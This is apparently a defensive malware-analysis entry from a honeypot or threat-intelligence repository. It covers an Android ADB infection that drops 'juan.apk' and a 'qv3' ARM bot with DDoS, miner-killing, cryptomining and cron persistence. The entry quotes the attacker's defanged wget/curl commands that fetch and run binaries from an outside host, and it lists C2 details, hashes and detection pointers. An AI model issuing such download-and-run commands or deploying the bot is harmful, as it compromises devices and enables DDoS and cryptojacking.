# 26 — ADB → `juan.apk` and `qv3` bot (DDoS, miner, killer)

Captured on 2026-12-11 from origin `64.89.163[.]224`. The binaries are not in the repository.

## Commands received
`wget/curl hxxp://64.89.163[.]224/juan.apk`, then `/armv7l` (saved as `b`) and `/armv5l` (`b5`), run in the background.

## APK `com.chingusapk.juan`
- Permissions: accessibility, device admin, notification access, overlay, package install/removal, writing secure settings, start at boot.
- `KyorijService` launches the binary `libbot.so` (four architectures) as a process and logs its output; several receivers and services restart it.
- Java source reconstructed with jadx.

## Native bot (ARM, symbols present)
- Default C2 `64.89.163[.]224:38491`, overridable with the variables `QV3_HOST` and `QV3_PORT`; custom "qv3" protocol with TEA encryption (`qv3_handshake`, `qv3_read`, `qv3_write`).
- DDoS (`qv3_flood_parse`, `qv3_attack_exec`), killing of other miners (`monero_kill`, `qv3_killer_*`), `qv3_locker_*`, self-replication `qv3_selfrep_run`, miner at `/tmp/.xmrig`.
- Persistence `qv3_persist_install`: `/etc/cron.d/qv3b` and re-download to `/tmp/.qv3u`.
- Limitations: the protocol and self-replication were not reconstructed in detail; the C2 was not contacted.

## Possible link
The address is in the same `/24` as three of the PostgreSQL ransom pages in folder 22 (`64.89.163[.]x`). This is not proof that it is the same operator.

## Samples
| File | Bytes | SHA-256 |
|---|---|---|
| `adb_juan.apk` | 1951913 | `4c431fa7f4ed75f43697a33a4c99c8839678a06d9245a820ccb4b0e22a0953eb` |
| `adb_armv5l` | 916640 | `535e55b503d45b5d75f87d33dcaafb5326b6286a4d97ff4d70d4cc83bd7ee4b2` |
| `adb_armv7l` | 703684 | `eb66c52b94ef368a673a04cd22ef2eca202223e9772a0370439f329c126cdd75` |

## Detection
YARA rules in `yara/juan_qv3_bot.yar`; IOCs in `ioc_feeds/`.
